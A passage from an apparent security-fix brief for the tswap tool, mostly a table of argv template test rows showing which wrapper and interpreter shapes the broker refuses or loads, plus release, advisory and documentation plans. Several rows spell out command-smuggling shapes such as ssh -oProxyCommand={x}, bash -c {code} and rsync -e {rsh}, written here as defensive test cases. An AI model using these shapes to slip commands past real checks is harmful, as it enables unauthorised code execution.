| R75 | `jshell ./x.jsh {f}` | Task 4's jshell rule refuses it first | **Standing sanction:** the same move, expected `"reads code from stdin"` |
| R99 | `fish -C echo {script}` | Task 3's fish entry refuses `-C` first: "'fish -C' runs inline code" | **Sanctioned (owner, 2026-12-02):** the same move, expected `"runs inline code"` |
| R119 | `sudo -c default ./deploy.sh {a}` | `-c` is in `WrapperValued`, so T68a's `WrapperOptionsExplained` explains it, the command is `./deploy.sh`: it **loads** | **Sanctioned (owner, 2026-12-02, recorded in round 3; a loosening, so sanctioned by name, not by the standing rule):** remove it from the refused theory and add it to `APlaceholderThatCantChooseTheProgram_Loads` as L31 (guard `^I?L[0-9]+$`, `:540`), with the comment "was R119 (T69: sudo's -c takes a value)" |
| R128 | `sudo -u {user}` | Task 2 step 6 refuses it first: "'sudo' with no command starts a shell reading stdin" (it was T68a's rule T) | **Standing sanction:** the same move, expected `"with no command starts a shell"` |

The full table follows. "Before" is the row's outcome on `main`, and "After" is its outcome with all four tasks. "Same"
means the same theory, the same `k` and the same message. The rule named is the one that decides it after T69.

| Row | argv | Before | After | Why |
|---|---|---|---|---|
| R1 | `["/usr/bin/timeout", "5", "{prog}", "./x"]` | refused at k=2 | same | walk unchanged; rule A |
| R2 | `["/usr/bin/sudo", "-u", "deploy", "{prog}"]` | refused at k=3 | same | rule A |
| R3 | `["/usr/bin/sudo", "./bin/{tool}", "x"]` | refused at k=1 | same | rule A |
| R4 | `["/usr/bin/nice", "-n", "5", "/usr/bin/timeout", "5", "{prog}"]` | refused at k=5 | same | rule A |
| R5 | `["/usr/bin/find", ".", "-name", "x", "-exec", "{prog}", ";"]` | refused at k=5 | same | names no program T69 changes |
| R6 | `["/usr/bin/npx", "tool", "{a}"]` | refused at k=2 | same | names no program T69 changes |
| R7 | `["/usr/bin/docker", "run", "img", "deploy", "{a}"]` | refused at k=4 | same | names no program T69 changes |
| R8 | `["/usr/bin/uv", "--directory", "/x", "run", "{a}"]` | refused at k=4 | same | names no program T69 changes |
| R9 | `["/usr/bin/npm", "{sub}", "{a}"]` | refused at k=1 | same | names no program T69 changes |
| R10 | `["/usr/bin/taskset", "-c0-3", "./x", "{a}"]` | refused at k=3 | same | names no program T69 changes |
| R11 | `["/usr/bin/wsl", "-d", "{distro}", "-e", "./deploy.sh"]` | refused at k=2 | same | names no program T69 changes |
| R12 | `["/usr/bin/wsl", "-e", "{prog}"]` | refused at k=2 | same | names no program T69 changes |
| R13 | `["/usr/bin/timeout", "{opt}", "5", "./deploy.sh"]` | refused at k=1 | same | `{opt}` is the duration; rule C |
| R14 | `["/usr/bin/find", ".", "-name", "{pat}"]` | refused at k=3 | same | names no program T69 changes |
| R15 | `["/usr/bin/sudo", "-{flag}", "./deploy.sh", "{a}"]` | refused at k=1 | same | placeholder option word not judged by the closing rule; rule T |
| R16 | `["/usr/bin/uv", "tool", "run", "{x}"]` | refused at k=3 | same | names no program T69 changes |
| R17 | `["/usr/bin/docker", "container", "run", "img", "{cmd}"]` | refused at k=4 | same | names no program T69 changes |
| R18 | `["/usr/bin/npm", "install", "{pkg}"]` | refused at k=2 | same | names no program T69 changes |
| R19 | `["/usr/bin/sudo", "--chdir", "{d}", "./deploy.sh"]` | refused at k=2 | same | `--chdir` valued; rule F |
| R20 | `["/usr/bin/sudo", "-D{d}", "./deploy.sh"]` | refused at k=1 | same | rule F |
| R21 | `["/usr/sbin/chroot", "{d}", "./deploy.sh"]` | refused at k=1 | same | rule F |
| R22 | `["/usr/bin/prlimit", "--nproc=10", "{prog}"]` | refused at k=2 | same | names no program T69 changes |
| R23 | `["/usr/bin/setpriv", "--reuid=1000", "./deploy.sh", "{a}"]` | refused at k=3 | same | names no program T69 changes |
| R24 | `["/lib64/ld-linux-x86-64.so.2", "{prog}"]` | refused at k=1 | same | names no program T69 changes |
| R25 | `["/usr/bin/java", "-jar", "{j}"]` | refused at k=2 | same | names no program T69 changes |
| R26 | `["/usr/bin/ssh", "-o", "{opt}", "host"]` | refused at k=2 | same | `-o` value holds a placeholder: not judged; rule H |
| R27 | `["/usr/bin/ssh", "-o{opt}", "host"]` | refused at k=1 | same | as R26 |
| R28 | `["/usr/bin/ssh", "-F", "{cfg}", "host"]` | refused at k=2 | same | `-F` value holds a placeholder; rule H |
| R29 | `["/usr/bin/ssh", "-J", "{jump}", "host"]` | refused at k=2 | same | rule H |
| R30 | `["/usr/bin/ssh", "-vI", "{lib}", "host"]` | refused at k=2 | same | rule H |
| R31 | `["/usr/bin/ssh", "{x}"]` | refused at k=1 | same | destination; rule H |
| R32 | `["/usr/bin/rsync", "-e", "{rsh}", "./src/", "host:/dst/"]` | refused at k=2 | same | names no program T69 changes |
| R33 | `["/usr/bin/rsync", "-a", "./src/", "{x}"]` | refused at k=3 | same | names no program T69 changes |
| R34 | `["/usr/bin/qemu-x86_64", "{prog}"]` | refused at k=1 | same | names no program T69 changes |
| R35 | `["/lib/i386-linux-gnu/ld-2.31.so", "{prog}"]` | refused at k=1 | same | names no program T69 changes |
| R36 | `["/usr/bin/tmux", "new-session", "{cmd}"]` | refused at k=2 | same | names no program T69 changes |
| R37 | `["/usr/bin/sudo", "{v}={x}", "./deploy.sh"]` | refused at k=1 | same | env-var operand, command `./deploy.sh`; rule A |
| R38 | `["/usr/bin/sudo", "BRANCH={b}", "./deploy.sh"]` | refused at k=1 | same | as R37 |
| R39 | `["/bin/bash", "./x.sh", "{a}{b}"]` | refused at k=2 | same | bash script `./x.sh`; rule C |
| R40 | `["/usr/bin/pip", "install", "{pkg}"]` | refused at k=2 | same | names no program T69 changes |
| R41 | `["/usr/bin/awk", "-f", "prog.awk", "--file={x}", "data.txt"]` | refused at k=3 | same | names no program T69 changes |
| R42 | `["/usr/bin/awk", "-f", "prog.awk", "-i", "{x}"]` | refused at k=4 | same | names no program T69 changes |
| R43 | `["/usr/bin/expect", "-f", "s.exp", "-f", "{x}"]` | refused at k=4 | same | expect script `s.exp`, no inline letter; all-after |
| R44 | `["/usr/bin/ssh", "-oProxyCommand={x}", "host"]` | refused at k=1 | refused first by Task 1 ssh -o key rule; moves to the existing-check theory, expected "runs a command" (standing sanction) |  |
| R45 | `["/usr/bin/ssh", "-o", "ProxyCommand={x}", "host"]` | refused at k=2 | as R44 |  |
| R46 | `["/usr/bin/awk", "-f", "prog.awk", "{file}"]` | refused at k=3 | same | names no program T69 changes |
| R47 | `["/usr/bin/npx", "--package={pkg}", "tool"]` | refused at k=1 | same | names no program T69 changes |
| R48 | `["/usr/bin/systemd-run", "--property={p}", "./deploy.sh"]` | refused at k=1 | same | names no program T69 changes |
| R49 | `["/usr/bin/sudo", "run-{tool}", "x"]` | refused at k=1 | same | rule A |
| R50 | `["/usr/bin/npm", "install", "--save-dev", "{pkg}"]` | refused at k=3 | same | names no program T69 changes |
| R51 | `["/usr/bin/npm", "view", "left-pad", "{pkg}"]` | refused at k=3 | same | names no program T69 changes |
| R52 | `["/usr/bin/uv", "tool", "list", "{x}"]` | refused at k=3 | same | names no program T69 changes |
| R53 | `["/usr/bin/poetry", "add", "requests", "{dep}"]` | refused at k=3 | same | names no program T69 changes |
| R54 | `["/usr/bin/kubectl", "get", "pods", "--kubeconfig={cfg}"]` | refused at k=3 | same | names no program T69 changes |
| R55 | `["/usr/bin/kubectl", "get", "pods", "--kubeconfig", "{cfg}"]` | refused at k=4 | same | names no program T69 changes |
| R56 | `["/usr/bin/kubectl", "scale", "--replicas", "{n}", "deploy/web"]` | refused at k=3 | same | names no program T69 changes |
| R57 | `["/usr/bin/doas", "-C", "{conf}", "./deploy.sh"]` | refused at k=2 | same | `-C` valued; rule F |
| R58 | `["/usr/bin/sshpass", "-e", "{prog}"]` | refused at k=2 | same | names no program T69 changes |
| R59 | `["/usr/bin/docker", "{sub}", "img"]` | refused at k=1 | same | names no program T69 changes |
| R60 | `["/usr/bin/docker", "container", "/x/run", "img", "{cmd}"]` | refused at k=4 | same | names no program T69 changes |
| R61 | `["/usr/bin/rsync", "-ae", "{rsh}", "./src/", "host:/dst/"]` | refused at k=2 | same | names no program T69 changes |
| R62 | `["/usr/bin/rsync", "./src/", "host:/dst/", "-avze", "{rsh}"]` | refused at k=4 | same | names no program T69 changes |
| R63 | `["/usr/bin/rsync", "--rsy", "{x}", "./src/", "host:/dst/"]` | refused at k=2 | same | names no program T69 changes |
| R64 | `["/usr/bin/rsync", "-avze{x}", "./src/", "host:/dst/"]` | refused at k=1 | same | names no program T69 changes |
| R65 | `["/usr/bin/ssh", "--", "-p", "{port}", "host"]` | refused at k=3 | refused first by Task 1 `CheckSsh` (`--`); moves, expected "runs the command in a remote shell" (sanctioned) |  |
| R66 | `["/usr/bin/php8.2", "{script}"]` | refused at k=1 | same | family name, not a `run` key; rule V/D |
| R67 | `["/usr/bin/ruby3.1", "./x.rb", "{a}"]` | refused at k=2 | same | rule V |
| R68 | `["/usr/bin/NODE22", "{f}"]` | refused at k=1 | same | names no program T69 changes |
| R69 | `["/usr/bin/command", "{a}", "-v"]` | refused at k=1 | same | names no program T69 changes |
| R70 | `["/usr/bin/sudo", "--chro", "{d}", "./deploy.sh"]` | refused at k=2 | refused first by Task 2 closing rule; moves, expected "has an option tswap doesn't know" (sanctioned) |  |
| R71 | `["/usr/lib64/ld64.so.2", "{prog}"]` | refused at k=1 | same | names no program T69 changes |
| R72 | `["/usr/bin/bun", "add", "{pkg}"]` | refused at k=2 | same | bun `add`: allowed by `run`; all-after |
| R73 | `["/usr/bin/bun", "run", "{x}"]` | refused at k=2 | same | bun `run {x}`: placeholder script; all-after |
| R74 | `["/usr/bin/bun", "x", "{pkg}"]` | refused at k=2 | same | bun `x`: scanned as bunx, nothing checked; all-after |
| R75 | `["/usr/bin/jshell", "./x.jsh", "{f}"]` | refused at k=2 | refused first by Task 4 jshell rule; moves, expected "reads code from stdin" (standing sanction) |  |
| R76 | `["/usr/bin/pip3.11", "install", "{pkg}"]` | refused at k=2 | same | names no program T69 changes |
| R77 | `["/usr/bin/rsync", "--config", "{cfg}", "--daemon"]` | refused at k=2 | same | names no program T69 changes |
| R78 | `["/usr/bin/rsync", "--rsh={x}", "./src/", "host:/dst/"]` | refused at k=1 | same | names no program T69 changes |
| R79 | `["/usr/bin/rsync", "--remote-option={x}", "./src/", "host:/dst/"]` | refused at k=1 | same | names no program T69 changes |
| R80 | `["/usr/bin/R", "-f", "{f}"]` | refused at k=2 | same | R: `-f`'s value is the script option; probe finds s=2; rule D |
| R81 | `["/usr/bin/php", "-S", "127.0.0.1:8000", "{router}"]` | refused at k=3 | same | `-S` value skipped by the probe (C1); s=3; rule D |
| R83 | `["/lib/libc.so", "{prog}"]` | refused at k=1 | same | names no program T69 changes |
| R84 | `["/usr/bin/kubectl1.29", "get", "pods", "{name}"]` | refused at k=3 | same | names no program T69 changes |
| R85 | `["/usr/bin/python3.13t", "{script}"]` | refused at k=1 | same | rule D |
| R86 | `["/usr/bin/python3.12-dbg", "./x.py", "{a}"]` | refused at k=2 | same | rule V |
| R87 | `["/usr/bin/find", ".", "-exec", "./rotate", "{a}", ";", "{op}", "{tool}", "+"]` | refused at k=6 | same | names no program T69 changes |
| R88 | `["/usr/bin/find", ".", "-exec", "./x", "{a}", "-delete", ";"]` | refused at k=4 | same | names no program T69 changes |
| R89 | `["/usr/bin/find", "/srv", "{a}-{b}"]` | refused at k=2 | same | names no program T69 changes |
| R90 | `["/usr/bin/sudo", "{a}-{b}", "./deploy.sh"]` | refused at k=1 | same | command word; rule A |
| R91 | `["/usr/bin/docker", "build", "-f", "{f}", "."]` | refused at k=3 | same | names no program T69 changes |
| R94 | `["/usr/bin/kubectl", "set", "image", "deploy/x", "app={tag}"]` | refused at k=4 | same | names no program T69 changes |
| R96 | `["/usr/bin/oc", "rsh", "-c", "c", "pod/x", "{cmd}"]` | refused at k=5 | same | names no program T69 changes |
| R97 | `["/usr/bin/node", "--env-file", ".env", "{script}"]` | refused at k=3 | same | value skipped by the probe (C1); s=3; rule D (pin) |
| R98 | `["/usr/bin/php", "--php-ini", "./php.ini", "{script}"]` | refused at k=3 | same | as R97 (pin) |
| R99 | `["/usr/bin/fish", "-C", "echo", "{script}"]` | refused at k=3 | refused first by Task 3 fish `-C`; moves, expected "runs inline code" (sanctioned) |  |
| R100 | `["/usr/bin/node", "--no-warnings", "./x.js", "{a}"]` | refused at k=3 | same | `OptionRegionExplained` not taught `KnownLong`; rule D |
| R102 | `["/lib/libc.musl-x86_64.so.1", "{prog}"]` | refused at k=1 | same | names no program T69 changes |
| R103 | `["/usr/bin/rsync", "{a}e", "{rsh}", "./src/", "host:/dst/"]` | refused at k=1 | same | names no program T69 changes |
| R104 | `["/usr/bin/find", ".", "{a}", "-exec", "./x", ";"]` | refused at k=2 | same | names no program T69 changes |
| R105 | `["/usr/bin/tclsh", "-encoding", "utf-8", "{script}"]` | refused at k=3 | same | tclsh `-encoding NAME` with a third word not starting with `-`; region unexplained to T68a; rule D |
| R106 | `["/usr/bin/fish", "-f", "somefeature", "{script}"]` | refused at k=3 | same | `-f` valued, value skipped (C1); s=3; rule D |
| R107 | `["/usr/bin/node", "--require", "./m.js", "--env-file", ".env", "{script}"]` | refused at k=5 | same | values skipped (C1); s=5; rule D (pin) |
| R108 | `["/usr/bin/python3", "-W", "ignore", "--check-hash-based-pycs", "always", "{script}"]` | refused at k=5 | same | values skipped (C1); s=5; rule D |
| R109 | `["/usr/bin/php", "-c", "ini", "--php-ini", "x", "{script}"]` | refused at k=5 | same | values skipped (C1); s=5; rule D (pin) |
| R110 | `["/usr/bin/python3", "-u", "./x.py", "{a}"]` | refused at k=3 | same | `-u` unexplained to T68a; rule D |
| R111 | `["/usr/bin/qemu-system-x86_64", "-hda", "{img}"]` | refused at k=2 | same | names no program T69 changes |
| R112 | `["/usr/bin/rsync", "-e={x}", "./src/", "host:/dst/"]` | refused at k=1 | same | names no program T69 changes |
| R113 | `["/usr/bin/rsync", "-M--rsh={x}", "./src/", "host:/dst/"]` | refused at k=1 | same | names no program T69 changes |
| R114 | `["/usr/bin/sudo", "--chdir={d}", "./deploy.sh"]` | refused at k=1 | same | rule F |
| R115 | `["/usr/bin/doas", "-C{c}", "./deploy.sh"]` | refused at k=1 | same | rule F |
| R116 | `["/usr/bin/rsync", "--dparam", "{p}", "--daemon"]` | refused at k=2 | same | names no program T69 changes |
| R117 | `["/usr/bin/flock", "--start", "0", "/run/lock/deploy", "{cmd}"]` | refused at k=4 | same | walk lands on `{cmd}`; rule A |
| R118 | `["/usr/bin/chrt", "-f", "-P", "100", "99", "{cmd}"]` | refused at k=5 | same | walk lands on `{cmd}`; rule A |
| R119 | `["/usr/bin/sudo", "-c", "default", "./deploy.sh", "{a}"]` | refused at k=4 | loads (sudo `-c` valued); becomes L31 (sanctioned) |  |
| R121 | `["/usr/bin/wsl", "--unregister", "{name}"]` | refused at k=2 | same | names no program T69 changes |
| R122 | `["/usr/bin/wsl", "--export", "{name}", "./x.tar"]` | refused at k=2 | same | names no program T69 changes |
| R123 | `["/usr/bin/wsl", "--set-version", "{name}", "2"]` | refused at k=2 | same | names no program T69 changes |
| R124 | `["/usr/bin/rsync", "--dp", "{p}", "--daemon"]` | refused at k=2 | same | names no program T69 changes |
| R125 | `["/usr/bin/sudo", "-nu", "deploy", "./deploy.sh", "{a}"]` | refused at k=4 | same | `run` explains `-nu`; T68a's flags don't; rule T |
| R126 | `["/usr/bin/sudo", "-B", "./deploy.sh", "{a}"]` | refused at k=3 | same | rule T |
| R128 | `["/usr/bin/sudo", "-u", "{user}"]` | refused at k=2 | refused first by Task 2 step 6; moves, expected "with no command starts a shell" (standing sanction) |  |
| R129 | `["/usr/bin/strace", "-b", "execve", "wsl", "-d", "{distro}", "-e", "./x"]` | refused at k=5 | same | names no program T69 changes |
| R130 | `["/usr/bin/xvfb-run", "-w", "3", "wsl", "--export", "{name}", "./x.tar"]` | refused at k=5 | same | names no program T69 changes |
| R134 | `["/usr/bin/podman", "unshare", "./x", "{a}"]` | refused at k=3 | same | names no program T69 changes |
| R137 | `["/usr/bin/kubectl", "edit", "deploy/x", "{field}"]` | refused at k=3 | same | names no program T69 changes |
| R138 | `["/usr/bin/oc", "new-app", "https://git.example/x", "{name}"]` | refused at k=3 | same | names no program T69 changes |
| R141 | `["/usr/bin/lxc", "file", "push", "./x", "{target}"]` | refused at k=4 | same | names no program T69 changes |
| R146 | `["/usr/bin/sudo", "-e", "./x", "{a}"]` | refused at k=3 | same | rule T |
| R147 | `["/usr/bin/sudo", "-l", "x", "{a}"]` | refused at k=3 | same | rule T |
| R159 | `["/usr/bin/oc", "login", "{server}"]` | refused at k=2 | same | names no program T69 changes |
| R160 | `["/usr/bin/find", "/srv", "{op}", "-name", "x", "-print"]` | refused at k=2 | same | names no program T69 changes |
| R161 | `["/usr/bin/rsync", "-a", "--password-file={f}", "./src/", "host::mod/"]` | refused at k=2 | same | names no program T69 changes |
| R162 | `["/usr/bin/rsync", "-aT", "{dir}", "./src/", "host:/dst/"]` | refused at k=2 | same | names no program T69 changes |
| R163 | `["/usr/bin/find", "/srv", "-name", "x", "{op}", "-exec", "./rotate", "{}", ";"]` | refused at k=4 | same | names no program T69 changes |
| R164 | `["/usr/bin/rsync", "-af", "{rule}", "./src/", "host:/dst/"]` | refused at k=2 | same | names no program T69 changes |
| R165 | `["/usr/bin/rsync", "--files-from={f}", "./src/", "host:/dst/"]` | refused at k=1 | same | names no program T69 changes |
| R166 | `["/usr/bin/rsync", "--copy-dest-per-dir", "{d}", "./src/", "host:/dst/"]` | refused at k=2 | same | names no program T69 changes |
| R167 | `["/usr/bin/rsync", "--rrsync-log-file", "{f}", "./src/", "host:/dst/"]` | refused at k=2 | same | names no program T69 changes |
| R168 | `["/usr/bin/rsync", "{a}--rsh={x}", "./src/", "host:/dst/"]` | refused at k=1 | same | names no program T69 changes |
| R169 | `["/usr/bin/rsync", "{a}-e={x}", "./src/", "host:/dst/"]` | refused at k=1 | same | names no program T69 changes |
| R170 | `["/usr/bin/kubectl", "get", "pods", "{a}--kubeconfig={cfg}"]` | refused at k=3 | same | names no program T69 changes |
| R171 | `["/usr/bin/ssh", "{a}-oProxyCommand={x}"]` | refused at k=1 | same | not an option word to `CheckSsh`; rule H |
| I1 | `["/bin/bash", "{script}"]` | refused at k=1 | same | rule D |
| I2 | `["/usr/bin/python3", "{m}"]` | refused at k=1 | same | rule D |
| I3 | `["/usr/bin/python3", "-m", "{mod}"]` | refused at k=2 | same | module holds a placeholder: not judged; `EndsOptions` kept for T68a; rule D |
| I4 | `["/usr/bin/node", "{f}"]` | refused at k=1 | same | rule D |
| I5 | `["/usr/bin/perl", "{f}"]` | refused at k=1 | same | rule D |
| I6 | `["/usr/bin/ruby", "{f}"]` | refused at k=1 | same | rule D |
| I7 | `["/usr/bin/pwsh", "-File", "{f}"]` | refused at k=2 | same | names no program T69 changes |
| I8 | `["/usr/bin/awk", "-f", "{f}", "data.txt"]` | refused at k=2 | same | names no program T69 changes |
| I9 | `["/usr/bin/perl", "-M", "{mod}", "./x.pl"]` | refused at k=2 | same | `-M` value holds a placeholder; probe skips it (C1); s=3; rule D |
| I10 | `["/usr/bin/sudo", "-u", "deploy", "/usr/bin/python3", "{s}"]` | refused at k=4 | same | rule D |
| I11 | `["/usr/bin/timeout", "5", "/bin/bash", "{s}"]` | refused at k=3 | same | rule D |
| I12 | `["/usr/bin/find", ".", "-exec", "/bin/bash", "{s}", ";"]` | refused at k=4 | same | rule D |
| I13 | `["/usr/bin/pwsh", "-File", "./x.ps1", "{a}"]` | refused at k=3 | same | names no program T69 changes |
| I14 | `["/usr/bin/python3", "-m", "tool", "{a}"]` | refused at k=3 | same | third-party module; `-m` ends the probe; rule D |
| I15 | `["/usr/bin/awk", "-f", "prog.awk", "{opt}"]` | refused at k=3 | same | names no program T69 changes |
| I16 | `["/usr/bin/expect", "-f", "s.exp", "{opt}"]` | refused at k=3 | same | all-after |
| R101 | `["/usr/bin/ssh", "host", "{cmd}"]` | refused, existing check | same | unchanged |
| R131 | `["/usr/bin/wsl", "-x", "{a}", "-e", "./x"]` | refused, existing check | same | names no program T69 changes |
| L1 | `["/usr/bin/sudo", "-u", "deploy", "./deploy.sh", "{a}"]` | loads | same |  |
| L2 | `["/usr/bin/timeout", "5", "./deploy.sh", "{a}"]` | loads | same |  |
| L3 | `["/usr/bin/timeout", "{secs}", "./deploy.sh"]` | loads | same | `{secs}` is the duration |
| L4 | `["/usr/bin/sudo", "./deploy.sh", "{opt}"]` | loads | same |  |
| L5 | `["/usr/bin/find", ".", "-exec", "./x", "{a}", ";"]` | loads | same | names no program T69 changes |
| L6 | `["/usr/bin/kubectl", "rollout", "restart", "deployment/{name}"]` | loads | same | names no program T69 changes |
| L7 | `["/usr/bin/git", "push", "origin", "{branch}"]` | loads | same | names no program T69 changes |
| L8 | `["/usr/bin/sudo", "-u", "{user}", "./deploy.sh"]` | loads | same | command present |
| L9 | `["/usr/bin/ssh", "-p", "{port}", "-l", "{user}", "-i", "/keys/id", "host"]` | loads | same | no `-o` key, no `--` |
| L10 | `["/usr/bin/ssh", "{host}"]` | loads | same |  |
| L11 | `["/usr/bin/rsync", "-a", "./src/", "host:/dst/{dir}"]` | loads | same | names no program T69 changes |
| L12 | `["/usr/bin/curl", "-sS", "https://example.org/{path}"]` | loads | same | names no program T69 changes |
| L13 | `["/bin/bash", "./x.sh", "--name={who}", "{who}"]` | loads | same |  |
| L14 | `["/bin/bash", "./x.sh", "--to={branch}"]` | loads | same |  |
| L15 | `["/usr/bin/ssh", "--", "{host}"]` | loads | same | `--` then destination only |
| L16 | `["/usr/bin/python3.12", "./x.py", "{a}"]` | loads | same |  |
| L17 | `["/usr/bin/find", ".", "-name", "{pat}", "-exec", "./x", "{a}", ";"]` | loads | same | names no program T69 changes |
| L18 | `["/usr/bin/kubectl", "get", "pods", "-l", "app=x", "{name}"]` | loads | same | names no program T69 changes |
| L19 | `["/usr/bin/python3.13t", "./x.py", "{a}"]` | loads | same |  |
| L20 | `["/bin/bash", "--", "./x.sh", "{a}"]` | loads | same |  |
| L21 | `["/usr/bin/find", ".", "-name", "{pat}"]` | loads | same | names no program T69 changes |
| L22 | `["/usr/bin/flock", "-w", "5", "/run/lock/x", "./deploy.sh", "{a}"]` | loads | same |  |
| L23 | `["/usr/bin/sudo", "-n", "./deploy.sh", "{a}"]` | loads | same | `-n` a flag |
| L24 | `["/usr/bin/sudo", "-nE", "-u", "deploy", "./deploy.sh", "{a}"]` | loads | same | `-nE` flags |
| L25 | `["/usr/bin/curl", "wsl", "{a}"]` | loads | same | names no program T69 changes |
| L26 | `["/usr/bin/docker", "image", "inspect", "{img}"]` | loads | same | names no program T69 changes |
| L27 | `["/usr/bin/kubectl", "config", "use-context", "{ctx}"]` | loads | same | names no program T69 changes |
| L28 | `["/usr/bin/sudo", "-h", "{host}", "./deploy.sh"]` | loads | same | `-h` takes `{host}`; command present |
| L29 | `["/usr/bin/rsync", "-a", "--exclude", "{pat}", "./src/", "host:/dst/"]` | loads | same | names no program T69 changes |
| L30 | `["/usr/bin/ssh", "-i", "/keys/id_{n}", "host"]` | loads | same |  |
| IL1 | `["/bin/bash", "./deploy.sh", "{a}"]` | loads | same |  |
| IL2 | `["/usr/bin/python3", "-W", "ignore", "./x.py", "{a}"]` | loads | same | `-W` value skipped (C1); s=3, k=4 |
| IL4 | `["/usr/bin/sudo", "/usr/bin/node", "./x.js", "{a}"]` | loads | same |  |
| IL5 | `["/usr/bin/find", ".", "-exec", "/bin/bash", "./x.sh", "{a}", ";"]` | loads | same |  |

Summary:
- 194 rows: 8 change (above), and 84 name a program T69 changes, are re-traced, and keep their outcome.
- 102 name no program T69 changes.
- New rows: L31 (the old R119), L32, L33 and R172.
- 0 unexplained changes.

**Which commit carries which change** (GLM r3 M-2): `./runtests.sh --unit` must pass after each task, so each
task's commit carries its own moves and rows, and its message names the sanctioned changes by row ID:
- Task 1: R65, R44, R45.
- Task 2: R70, R119 → L31, R172, R128.
- Task 3: R99; the `OptionRegionExplained` line, pinned by two new load rows L32 `["/bin/bash", "-o", "pipefail",
  "./x.sh", "{a}"]` and L33 `["/bin/sh", "-o", "errexit", "./x.sh", "{a}"]` (break-it-once: drop the line, L32 and L33
  must fail; GLM r5 I-5).
- Task 4: R75, and the probe change (C1 below), pinned by R97, R98, R107 and R109.

New broker rows:
- **R172** `["/usr/bin/flock", "--start", "0", "/run/lock/x", "/bin/bash", "-c", "{code}"]` in
  `APlaceholderTheExistingCheckRefuses_KeepsItsMessage`, expected `"runs inline code"`: the existing check now reaches
  `bash -c` (MiMo r2 M-I).
- **L31**, the old R119 (above).

## Docs

- **In the fix commits:** no doc text that describes either shape, and no release-note text.
- **Release order** (owner's decision, 2026-12-02: a public PR, released within the same hour):
  1. The full suite runs locally under the suite lock, plus the VM run.
  2. The PR is pushed, and CI is awaited.
  3. Straight away after CI: merge, tag, and publish the advisory. The advisory is never published before the
     release exists.
  - The PR body names no argument shape: "Fixes a security issue; details in the advisory at release."
  - Test names stay as they are (no renaming to hide them).
- **The release-note line** is added in the release PR, not by T69. Give it in the report: "run and broker
  templates: argument shapes that could run a command or code tswap didn't check are now refused, and so is an
  option of a wrapper such as sudo, timeout or flock, or of a shell or interpreter, that tswap doesn't know, including
  an abbreviation. An interpreter's option that reads code from stdin, from its arguments or from a module is
  refused too: `python -i`, and `python -m <module>` for every standard-library module except venv, ensurepip,
  unittest, compileall, py_compile, site, sysconfig, platform, calendar and zipapp; `node -i`, `node --import data:…`;
  `php -a`; `jshell`; and others. Check templates and scripts before upgrading: one refused template stops the whole
  broker configuration loading, so load the `broker.json` with the new version (start it once, or run the broker
  tests) before upgrading the running broker. php's `-d` accepts only memory_limit,
  max_execution_time, error_reporting, display_errors, display_startup_errors, log_errors, date.timezone,
  default_charset, precision, serialize_precision, html_errors, implicit_flush and output_buffering, with plain values;
  put other php settings in a php.ini of your own. A code file named by an option (`--import`, `-r`,
  `-f`, …) must be a plain path of letters, digits, `.`, `_`, `/` and `-`: rename it or load it from a script of
  your own. BusyBox spellings of these tools' options are refused, since the tables
  are GNU's and util-linux's (advisory GHSA-3qjj-r586-r785)."
  (GLM r2 M-9, GLM r5 M-4.)
- **The window before publication.** A fix PR on the public repository shows its test rows as soon as it is opened.
  The owner accepts that window, kept within the hour by the order above (GLM r2 M-8).
- **After publication** (a follow-up commit the owner asks for; draft it in the report, don't commit it):
  - `docs/security-model.md`, the "Casual exfiltration via `run`" row: "A wrapper tswap trusts (`sudo`, `timeout`,
    `flock`, `chrt`, …) with an option tswap doesn't know, or spelt in a form it doesn't parse (an abbreviation), is
    refused, since where its command starts can't be told; after `ssh … --` the next word is the destination and
    anything after it a remote command."
  - `docs/commands.md`'s `run` section, beside its refusals: the same sentence. The release note in full, naming both
    shapes and the advisory.

## Out of scope

- The untrusted wrappers' valued lists (`strace`, `ltrace`, `nsenter`, `runuser`, `npx`, `systemd-run`).
  `CheckWrapper` (`:1214-1216`) and `BashLauncherWalk`'s rule 2 (`:1047-1049`) already check every later word after
  them. Only `ProgramPositions` (used by `GetFileTokenRefusal`) follows `WrappedCommand` for them, so a missing valued
  option there can move a `{{@file}}` check off the command. Name it in a follow-up issue, filed after publication.
- `wsl`/`wslg` (their own walks, T51 and T65).
- Startup files a shell finds through its environment (`BASH_ENV`, `ENV`, `ZDOTDIR`): `run` passes the caller's
  environment, which isn't argv, and the files are code from a file, which `run`'s model allows.
- Interpreters `run` doesn't know, which T68a's broker list names (`irb`, `luajit`, `raku`, `groovy`, `coffee`,
  `ts-node`, `tsx`): programs in no `run` table, the documented residual. Name them in the follow-up issue, filed
  after publication (GLM r6 Minor 11).
- `taskset` (closed by T64; unchanged).
- Resolving getopt_long abbreviations to their option: refused instead (fail closed); a later brief may resolve unique
  prefixes against the tables above.

## Questions for the owner

None open. The `@`/`node:` over-refusal of the code-file allow-list is decided and documented; allowing either would
be a loosening for the owner. Standing sanction (owner, 2026-12-02): a broker test row that stays refused and only changes its expected
reason to an earlier, stricter check's message is sanctioned without asking. A loosening, or any other assertion
change, still needs the owner and goes here as a question.

## Report

Write it outside the clone (`/tmp/t69-report.md`, or in your final message), never inside the repository, where
`SpellingTests` and `DocLinkTests` would read it (GLM r2 M-10, MiMo r2 M-H). It contains:
- the commit shas;
- each test's first failure, quoted;
- each break-it-once mutation and the test that failed under it;
- the `./runtests.sh --unit` summary after each task, and the full `./runtests.sh` summary at the end;
- every existing row whose outcome changed (expected: none);
- the release-note line;
- the after-publication doc text;
- the follow-up issue text (untrusted wrappers in `ProgramPositions`).

## Amendment history

- **Round 1 (2026-12-02).** Written from T68a's proposed issue and the controller's brief. Every parser table was read
  from the cited source.

  Three more shapes in the same class came up while reading the sources:
  - chrt's optional priority (master `chrt.c:611`), W6;
  - flock's `--fd` has no lock-file operand, so `--fd=3` hides the command today, W3;
  - a short cluster ending in a value-taking letter (`sudo -nu`, `timeout -fk`), W11 and W12.

  Also found:
  - an unknown sudo `-c` hides a later `-s` from `OwnOptions`, W8;
  - chrt's `-s` entry is not a chrt option.
- **Round 2 (MiMo r1, 2026-12-02).** I-1: T69 commits no release-note text. The file-ownership row and the Docs
  section now agree. The release order is stated in Docs, and the release-note line is added in the release PR. M-1:
  nice's legacy test is spelt as the source's (`nice.c:123`), and the brief says which words it matches. M-2: chrt's
  `-d -s` row is refused by the closing rule, and `-s` is not to be added back. M-3: until publication, commit
  messages name only the task, the member and the row IDs, and the break-it-once evidence goes in the report.
- **Round 2 Minors (MiMo r1 M-4 to M-7, 2026-12-02).** Citations: the shell-option refusal `:1144-1150`, nice
  `:57-63` and `:140`, `CheckSsh`'s reason `:1732`. Each refused W row now names the `Program` it asserts. The
